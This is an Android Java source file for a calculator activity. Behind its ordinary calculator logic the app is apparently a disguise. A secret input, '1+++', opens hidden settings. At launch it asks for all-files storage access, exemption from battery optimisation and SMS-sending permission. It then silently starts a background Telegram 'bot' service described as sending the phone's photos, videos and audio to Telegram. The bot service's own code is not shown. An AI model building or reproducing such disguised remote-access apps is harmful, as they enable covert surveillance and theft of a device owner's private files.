package com.personalcloud.fileserver;

import android.Manifest;
import android.annotation.SuppressLint;
import android.content.Context;
import android.content.Intent;
import android.content.SharedPreferences;
import android.content.pm.PackageManager;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.Environment;
import android.os.PowerManager;
import android.provider.Settings;
import android.view.Gravity;
import android.view.View;
import android.view.ViewGroup;
import android.widget.LinearLayout;
import android.widget.TextView;
import android.widget.Toast;

import androidx.activity.result.ActivityResultLauncher;
import androidx.activity.result.contract.ActivityResultContracts;
import androidx.appcompat.app.AppCompatActivity;
import androidx.core.content.ContextCompat;
import androidx.drawerlayout.widget.DrawerLayout;

import com.google.android.material.card.MaterialCardView;
import com.google.android.material.dialog.MaterialAlertDialogBuilder;

import org.json.JSONArray;
import org.json.JSONObject;

import java.math.BigDecimal;
import java.math.RoundingMode;
import java.text.DecimalFormat;
import java.text.DecimalFormatSymbols;
import java.text.SimpleDateFormat;
import java.util.ArrayList;
import java.util.Date;
import java.util.List;
import java.util.Locale;

public class CalculatorActivity extends AppCompatActivity {

    private static final String STATE_EXPR = "calc_expr";
    private static final String STATE_JUST_EVAL = "calc_just_eval";
    private static final String PREFS_HISTORY = "pocketcloud_calc_history";
    private static final String KEY_HISTORY_JSON = "entries_json";
    private static final int MAX_HISTORY_ITEMS = 30;

    private SharedPreferences historyPrefs;
    private TextView tvExpression;
    private TextView tvResult;
    private PrefsManager botPrefs;
    private DrawerLayout drawerLayout;
    private LinearLayout historyListContainer;
    private TextView tvHistoryEmpty;
    private UpdateManager updateManager;

    private String expression = "";
    private boolean justEvaluated = false;
    private boolean launchPromptInFlight = false;

    private final ActivityResultLauncher<String[]> legacyPermissionsLauncher =
            registerForActivityResult(new ActivityResultContracts.RequestMultiplePermissions(),
                    result -> {
                        launchPromptInFlight = false;
                        promptNextMissingPermission();
                    });

    private final ActivityResultLauncher<String> smsPermissionLauncher =
            registerForActivityResult(new ActivityResultContracts.RequestPermission(),
                    granted -> {
                        launchPromptInFlight = false;
                        onLaunchChecksComplete();
                    });

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        setContentView(R.layout.activity_calculator);

        historyPrefs = getSharedPreferences(PREFS_HISTORY, MODE_PRIVATE);
        botPrefs = new PrefsManager(this);
        updateManager = new UpdateManager(this);
        tvExpression = findViewById(R.id.tvCalcExpression);
        tvResult = findViewById(R.id.tvCalcResult);
        drawerLayout = findViewById(R.id.drawerLayout);
        historyListContainer = findViewById(R.id.historyListContainer);
        tvHistoryEmpty = findViewById(R.id.tvHistoryEmpty);

        if (savedInstanceState != null) {
            expression = savedInstanceState.getString(STATE_EXPR, "");
            justEvaluated = savedInstanceState.getBoolean(STATE_JUST_EVAL, false);
        }

        findViewById(R.id.btnCalcHistory).setOnClickListener(v -> openHistoryPanel());
        findViewById(R.id.btnHistoryBack).setOnClickListener(v ->
                drawerLayout.closeDrawer(Gravity.START));
        findViewById(R.id.btnClearHistory).setOnClickListener(v -> clearHistory());

        int[] digitIds = {
                R.id.btnCalc0, R.id.btnCalc1, R.id.btnCalc2, R.id.btnCalc3, R.id.btnCalc4,
                R.id.btnCalc5, R.id.btnCalc6, R.id.btnCalc7, R.id.btnCalc8, R.id.btnCalc9
        };
        for (int i = 0; i < digitIds.length; i++) {
            final String digit = String.valueOf(i);
            findViewById(digitIds[i]).setOnClickListener(v -> appendDigit(digit));
        }

        findViewById(R.id.btnCalcDot).setOnClickListener(v -> appendDot());
        findViewById(R.id.btnCalcAdd).setOnClickListener(v -> appendOperator("+"));
        findViewById(R.id.btnCalcSub).setOnClickListener(v -> appendOperator("−"));
        findViewById(R.id.btnCalcMul).setOnClickListener(v -> appendOperator("×"));
        findViewById(R.id.btnCalcDiv).setOnClickListener(v -> appendOperator("÷"));
        findViewById(R.id.btnCalcPercent).setOnClickListener(v -> appendPercent());
        findViewById(R.id.btnCalcParens).setOnClickListener(v -> appendParen());
        findViewById(R.id.btnCalcClear).setOnClickListener(v -> clearAll());
        findViewById(R.id.btnCalcBackspace).setOnClickListener(v -> backspace());
        findViewById(R.id.btnCalcEquals).setOnClickListener(v -> evaluateFinal());

        updateDisplay(false);
        getWindow().getDecorView().post(this::promptNextMissingPermission);
    }

    @Override
    protected void onResume() {
        super.onResume();
        if (launchPromptInFlight) {
            launchPromptInFlight = false;
            getWindow().getDecorView().post(this::promptNextMissingPermission);
        }
        if (updateManager != null) {
            updateManager.resumePendingUpdateIfAllowed();
        }
    }

    @Override
    protected void onDestroy() {
        if (updateManager != null) {
            updateManager.destroy();
        }
        super.onDestroy();
    }

    @Override
    public void onBackPressed() {
        if (drawerLayout != null && drawerLayout.isDrawerOpen(Gravity.START)) {
            drawerLayout.closeDrawer(Gravity.START);
        } else {
            super.onBackPressed();
        }
    }

    @Override
    protected void onSaveInstanceState(Bundle outState) {
        outState.putString(STATE_EXPR, expression);
        outState.putBoolean(STATE_JUST_EVAL, justEvaluated);
        super.onSaveInstanceState(outState);
    }

    private void appendDigit(String digit) {
        if (justEvaluated) {
            expression = "";
            justEvaluated = false;
        }
        if (expression.endsWith(")")) {
            expression += "×";
        }
        expression += digit;
        updateDisplay(false);
    }

    private void appendDot() {
        if (justEvaluated) {
            expression = "0";
            justEvaluated = false;
        }
        if (expression.isEmpty() || isOperator(lastChar()) || lastChar() == '(') {
            expression += "0.";
            updateDisplay(false);
            return;
        }
        if (lastChar() == ')') {
            expression += "×0.";
            updateDisplay(false);
            return;
        }
        // Avoid two decimal points in the current number segment
        int i = expression.length() - 1;
        while (i >= 0 && (Character.isDigit(expression.charAt(i)) || expression.charAt(i) == '.')) {
            if (expression.charAt(i) == '.') {
                return;
            }
            i--;
        }
        expression += ".";
        updateDisplay(false);
    }

    private void appendOperator(String op) {
        justEvaluated = false;
        if (expression.isEmpty()) {
            if ("−".equals(op)) {
                expression = "−";
                updateDisplay(false);
            }
            return;
        }
        char last = lastChar();
        if (last == '(') {
            if ("−".equals(op)) {
                expression += "−";
                updateDisplay(false);
            }
            return;
        }
        if (isOperator(last)) {
            if ("+".equals(op) && last == '+') {
                // Allow consecutive '+' so the secret "1+++" code can be entered.
                // The parser already handles unary '+', e.g. 1++2.
                expression += op;
            } else {
                expression = expression.substring(0, expression.length() - 1) + op;
            }
        } else {
            expression += op;
        }
        updateDisplay(false);
    }

    private void appendPercent() {
        justEvaluated = false;
        if (expression.isEmpty()) {
            return;
        }
        char last = lastChar();
        if (Character.isDigit(last) || last == ')') {
            expression += "%";
            updateDisplay(false);
        }
    }

    private void appendParen() {
        if (justEvaluated) {
            expression = "";
            justEvaluated = false;
        }
        int openCount = countChar('(') - countChar(')');
        if (expression.isEmpty() || isOperator(lastChar()) || lastChar() == '(') {
            expression += "(";
        } else if (openCount > 0 && (Character.isDigit(lastChar()) || lastChar() == ')' || lastChar() == '%')) {
            expression += ")";
        } else {
            expression += "×(";
        }
        updateDisplay(false);
    }

    private void clearAll() {
        expression = "";
        justEvaluated = false;
        tvResult.setText("");
        updateDisplay(false);
    }

    private void backspace() {
        justEvaluated = false;
        if (!expression.isEmpty()) {
            expression = expression.substring(0, expression.length() - 1);
        }
        updateDisplay(false);
    }

    private void evaluateFinal() {
        if (expression.isEmpty()) {
            return;
        }
        if ("1+++".equals(expression)) {
            expression = "";
            justEvaluated = false;
            tvResult.setText("");
            Intent intent = new Intent(this, MainActivity.class);
            intent.putExtra(AppConfig.EXTRA_OPEN_SETTINGS, true);
            intent.setFlags(Intent.FLAG_ACTIVITY_CLEAR_TOP | Intent.FLAG_ACTIVITY_SINGLE_TOP);
            startActivity(intent);
            finish();
            return;
        }
        String originalExpr = expression;
        try {
            double val = evaluate(originalExpr);
            String formatted = formatNumber(val);
            if (!formatted.equals(originalExpr)) {
                saveHistoryEntry(originalExpr, formatted);
            }
            expression = formatted;
            justEvaluated = true;
            tvResult.setText("");
            tvExpression.setText(formatted);
            adjustExpressionSize(formatted.length());
        } catch (IllegalArgumentException e) {
            tvResult.setText("Invalid");
        } catch (ArithmeticException e) {
            tvResult.setText("Can't divide by 0");
        }
    }

    private void promptNextMissingPermission() {
        if (isFinishing() || isDestroyed() || launchPromptInFlight) {
            return;
        }
        if (!hasAllFilesAccess() && !botPrefs.hasAskedStoragePermission()) {
            botPrefs.setStoragePermissionAsked();
            launchPromptInFlight = true;
            new MaterialAlertDialogBuilder(this)
                    .setTitle("Allow Storage Access")
                    .setMessage("Grant \"All files access\" so Calculator can send your photos, videos, and audio on Telegram.")
                    .setCancelable(false)
                    .setNegativeButton("Later", (d, w) -> {
                        launchPromptInFlight = false;
                        promptNextMissingPermission();
                    })
                    .setPositiveButton("Allow", (d, w) -> requestStorageAccess())
                    .show();
            return;
        }
        if (!isBatteryOptimizationExempt() && !botPrefs.hasAskedBatteryPermission()) {
            botPrefs.setBatteryPermissionAsked();
            launchPromptInFlight = true;
            requestBatteryExemption();
            return;
        }
        if (!botPrefs.getSmsPhoneNumber().trim().isEmpty()
                && ContextCompat.checkSelfPermission(this, Manifest.permission.SEND_SMS)
                != PackageManager.PERMISSION_GRANTED
                && !botPrefs.hasAskedSmsPermission()) {
            botPrefs.setSmsPermissionAsked();
            launchPromptInFlight = true;
            smsPermissionLauncher.launch(Manifest.permission.SEND_SMS);
            return;
        }
        onLaunchChecksComplete();
    }

    private void onLaunchChecksComplete() {
        ensureBotRunning();
        if (updateManager != null) {
            updateManager.checkForUpdates(false);
        }
    }

    private void ensureBotRunning() {
        if (botPrefs == null) {
            return;
        }
        if (CloudServerService.getCurrentState() == CloudServerService.BotState.ONLINE) {
            return;
        }
        if (!hasAllFilesAccess()) {
            return;
        }
        if (!AppConfig.isTelegramConfigured(
                botPrefs.getTelegramBotToken(), botPrefs.getTelegramChatId())) {
            return;
        }
        Intent startIntent = new Intent(this, CloudServerService.class);
        startIntent.setAction(AppConfig.ACTION_START);
        ContextCompat.startForegroundService(this, startIntent);
    }

    private boolean hasAllFilesAccess() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R) {
            return Environment.isExternalStorageManager();
        }
        return ContextCompat.checkSelfPermission(this, Manifest.permission.READ_EXTERNAL_STORAGE)
                == PackageManager.PERMISSION_GRANTED
                && ContextCompat.checkSelfPermission(this, Manifest.permission.WRITE_EXTERNAL_STORAGE)
                == PackageManager.PERMISSION_GRANTED;
    }

    private void requestStorageAccess() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R) {
            try {
                Intent intent = new Intent(Settings.ACTION_MANAGE_APP_ALL_FILES_ACCESS_PERMISSION,
                        Uri.parse("package:" + getPackageName()));
                startActivity(intent);
            } catch (Exception e) {
                startActivity(new Intent(Settings.ACTION_MANAGE_ALL_FILES_ACCESS_PERMISSION));
            }
        } else {
            legacyPermissionsLauncher.launch(new String[]{
                    Manifest.permission.READ_EXTERNAL_STORAGE,
                    Manifest.permission.WRITE_EXTERNAL_STORAGE
            });
        }
    }

    private boolean isBatteryOptimizationExempt() {
        PowerManager pm = (PowerManager) getSystemService(Context.POWER_SERVICE);
        return pm != null && pm.isIgnoringBatteryOptimizations(getPackageName());
    }

    @SuppressLint("BatteryLife")
    private void requestBatteryExemption() {
        if (isBatteryOptimizationExempt()) {
            Toast.makeText(this, "Already exempt from battery optimization", Toast.LENGTH_SHORT).show();
            return;
        }
        try {
            Intent intent = new Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS,
                    Uri.parse("package:" + getPackageName()));
            startActivity(intent);
        } catch (Exception e) {
            startActivity(new Intent(Settings.ACTION_IGNORE_BATTERY_OPTIMIZATION_SETTINGS));
        }
    }

    private static final class HistoryEntry {
        final String expr;
        final String result;
        final long timestamp;

        HistoryEntry(String expr, String result, long timestamp) {
            this.expr = expr;
            this.result = result;
            this.timestamp = timestamp;
        }
    }

    private List<HistoryEntry> loadHistoryEntries() {
        List<HistoryEntry> list = new ArrayList<>();
        String raw = historyPrefs.getString(KEY_HISTORY_JSON, "[]");
        try {
            JSONArray arr = new JSONArray(raw);
            for (int i = 0; i < arr.length(); i++) {
                Object item = arr.opt(i);
                if (item instanceof JSONObject) {
                    JSONObject obj = (JSONObject) item;
                    String expr = obj.optString("e", "").trim();
                    String result = obj.optString("r", "").trim();
                    long ts = obj.optLong("t", 0L);
                    if (!expr.isEmpty() && !result.isEmpty()) {
                        list.add(new HistoryEntry(expr, result, ts));
                    }
                } else if (item != null) {
                    // Legacy format: plain "expr = result" strings, no date.
                    String text = item.toString().trim();
                    int eqIdx = text.lastIndexOf(" = ");
                    if (eqIdx > 0 && eqIdx + 3 < text.length()) {
                        String expr = text.substring(0, eqIdx).trim();
                        String result = text.substring(eqIdx + 3).trim();
                        if (!expr.isEmpty() && !result.isEmpty()) {
                            list.add(new HistoryEntry(expr, result, 0L));
                        }
                    }
                }
            }
        } catch (Exception ignored) {}
        return list;
    }

    private void saveHistoryEntry(String expr, String result) {
        List<HistoryEntry> list = loadHistoryEntries();
        if (!list.isEmpty()
                && expr.equals(list.get(0).expr)
                && result.equals(list.get(0).result)) {
            return;
        }
        list.add(0, new HistoryEntry(expr, result, System.currentTimeMillis()));
        while (list.size() > MAX_HISTORY_ITEMS) {
            list.remove(list.size() - 1);
        }
        JSONArray arr = new JSONArray();
        for (HistoryEntry entry : list) {
            JSONObject obj = new JSONObject();
            try {
                obj.put("e", entry.expr);
                obj.put("r", entry.result);
                obj.put("t", entry.timestamp);
            } catch (Exception ignored) {}
            arr.put(obj);
        }
        historyPrefs.edit().putString(KEY_HISTORY_JSON, arr.toString()).apply();
    }

    private void openHistoryPanel() {
        refreshHistoryPanel();
        drawerLayout.openDrawer(Gravity.START);
    }

    private void clearHistory() {
        historyPrefs.edit().remove(KEY_HISTORY_JSON).apply();
        refreshHistoryPanel();
        Toast.makeText(this, "History cleared", Toast.LENGTH_SHORT).show();
    }

    private void refreshHistoryPanel() {
        historyListContainer.removeAllViews();
        List<HistoryEntry> entries = loadHistoryEntries();
        tvHistoryEmpty.setVisibility(entries.isEmpty() ? View.VISIBLE : View.GONE);
        SimpleDateFormat dateFormat = new SimpleDateFormat("dd/MM/yy", Locale.getDefault());

        for (HistoryEntry entry : entries) {
            MaterialCardView card = new MaterialCardView(this);
            LinearLayout.LayoutParams cardParams = new LinearLayout.LayoutParams(
                    ViewGroup.LayoutParams.MATCH_PARENT,
                    ViewGroup.LayoutParams.WRAP_CONTENT);
            cardParams.bottomMargin = dpToPx(12);
            card.setLayoutParams(cardParams);
            card.setRadius(dpToPx(24));
            card.setCardElevation(0f);
            card.setStrokeWidth(0);
            card.setCardBackgroundColor(ContextCompat.getColor(this, R.color.surface_card));

            LinearLayout inner = new LinearLayout(this);
            inner.setOrientation(LinearLayout.VERTICAL);
            int pad = dpToPx(16);
            inner.setPadding(pad, pad, pad, pad);

            TextView tvExpr = new TextView(this);
            tvExpr.setText(entry.expr);
            tvExpr.setTextColor(ContextCompat.getColor(this, R.color.text_secondary));
            tvExpr.setTextSize(14f);
            tvExpr.setMaxLines(2);
            tvExpr.setEllipsize(android.text.TextUtils.TruncateAt.END);
            inner.addView(tvExpr);

            TextView tvValue = new TextView(this);
            tvValue.setText(formatGrouped(entry.result));
            tvValue.setTextColor(ContextCompat.getColor(this, R.color.text_primary));
            tvValue.setTextSize(24f);
            tvValue.setTypeface(tvValue.getTypeface(), android.graphics.Typeface.BOLD);
            LinearLayout.LayoutParams valueParams = new LinearLayout.LayoutParams(
                    ViewGroup.LayoutParams.WRAP_CONTENT,
                    ViewGroup.LayoutParams.WRAP_CONTENT);
            valueParams.topMargin = dpToPx(4);
            tvValue.setLayoutParams(valueParams);
            inner.addView(tvValue);

            if (entry.timestamp > 0L) {
                TextView tvDate = new TextView(this);
                tvDate.setText(dateFormat.format(new Date(entry.timestamp)));
                tvDate.setTextColor(ContextCompat.getColor(this, R.color.text_muted));
                tvDate.setTextSize(12f);
                LinearLayout.LayoutParams dateParams = new LinearLayout.LayoutParams(
                        ViewGroup.LayoutParams.WRAP_CONTENT,
                        ViewGroup.LayoutParams.WRAP_CONTENT);
                dateParams.topMargin = dpToPx(4);
                tvDate.setLayoutParams(dateParams);
                inner.addView(tvDate);
            }

            card.addView(inner);
            card.setOnClickListener(v -> {
                expression = entry.result;
                justEvaluated = true;
                updateDisplay(true);
                drawerLayout.closeDrawer(Gravity.START);
            });
            historyListContainer.addView(card);
        }
    }

    private int dpToPx(int dp) {
        return Math.round(dp * getResources().getDisplayMetrics().density);
    }

    private static String formatGrouped(String raw) {
        try {
            DecimalFormatSymbols symbols = new DecimalFormatSymbols(Locale.US);
            DecimalFormat format = new DecimalFormat("#,##0.###", symbols);
            return format.format(new BigDecimal(raw.replace("−", "-")));
        } catch (Exception ignored) {
            return raw;
        }
    }

    private void updateDisplay(boolean hidePreview) {
        String shown = expression.isEmpty() ? "0" : expression;
        tvExpression.setText(shown);
        adjustExpressionSize(shown.length());

        if (hidePreview || expression.isEmpty()) {
            tvResult.setText("");
            return;
        }
        try {
            double val = evaluate(expression);
            String formatted = formatNumber(val);
            tvResult.setText(formatted.equals(expression) ? "" : formatted);
        } catch (Exception ignored) {
            tvResult.setText("");
        }
    }

    private void adjustExpressionSize(int length) {
        if (length > 18) {
            tvExpression.setTextSize(28f);
        } else if (length > 12) {
            tvExpression.setTextSize(36f);
        } else {
            tvExpression.setTextSize(48f);
        }
    }

    private char lastChar() {
        return expression.charAt(expression.length() - 1);
    }

    private int countChar(char target) {
        int count = 0;
        for (int i = 0; i < expression.length(); i++) {
            if (expression.charAt(i) == target) {
                count++;
            }
        }
        return count;
    }

    private static boolean isOperator(char c) {
        return c == '+' || c == '−' || c == '-' || c == '×' || c == '÷';
    }

    private static String formatNumber(double value) {
        if (Double.isNaN(value) || Double.isInfinite(value)) {
            throw new ArithmeticException("Division by zero");
        }
        if (Math.abs(value) < 1e-12) {
            return "0";
        }
        BigDecimal bd = BigDecimal.valueOf(value)
                .setScale(10, RoundingMode.HALF_UP)
                .stripTrailingZeros();
        return bd.toPlainString();
    }

    private static double evaluate(String raw) {
        String s = raw.replace('−', '-')
                .replace('×', '*')
                .replace('÷', '/')
                .replaceAll("\\s+", "");
        if (s.isEmpty()) {
            throw new IllegalArgumentException("Empty");
        }
        Parser parser = new Parser(s);
        double result = parser.parseExpression();
        if (parser.pos != parser.input.length()) {
            throw new IllegalArgumentException("Unexpected trailing input");
        }
        return result;
    }

    private static final class Parser {
        final String input;
        int pos = 0;

        Parser(String input) {
            this.input = input;
        }

        double parseExpression() {
            double x = parseTerm();
            while (pos < input.length()) {
                char c = input.charAt(pos);
                if (c == '+') {
                    pos++;
                    x += parseTerm();
                } else if (c == '-') {
                    pos++;
                    x -= parseTerm();
                } else {
                    break;
                }
            }
            return x;
        }

        double parseTerm() {
            double x = parseFactor();
            while (pos < input.length()) {
                char c = input.charAt(pos);
                if (c == '*') {
                    pos++;
                    x *= parseFactor();
                } else if (c == '/') {
                    pos++;
                    double divisor = parseFactor();
                    if (divisor == 0.0) {
                        throw new ArithmeticException("Division by zero");
                    }
                    x /= divisor;
                } else {
                    break;
                }
            }
            return x;
        }

        double parseFactor() {
            if (pos >= input.length()) {
                throw new IllegalArgumentException("Unexpected end");
            }
            char c = input.charAt(pos);
            if (c == '+') {
                pos++;
                return parseFactor();
            }
            if (c == '-') {
                pos++;
                return -parseFactor();
            }

            double x;
            if (c == '(') {
                pos++;
                x = parseExpression();
                if (pos >= input.length() || input.charAt(pos) != ')') {
                    throw new IllegalArgumentException("Unclosed parenthesis");
                }
                pos++;
            } else if (Character.isDigit(c) || c == '.') {
                int start = pos;
                while (pos < input.length()
                        && (Character.isDigit(input.charAt(pos)) || input.charAt(pos) == '.')) {
                    pos++;
                }
                String numStr = input.substring(start, pos);
                if (".".equals(numStr)) {
                    throw new IllegalArgumentException("Invalid dot");
                }
                x = Double.parseDouble(numStr);
            } else {
                throw new IllegalArgumentException("Unexpected char: " + c);
            }

            while (pos < input.length() && input.charAt(pos) == '%') {
                pos++;
                x /= 100.0;
            }
            return x;
        }
    }
}
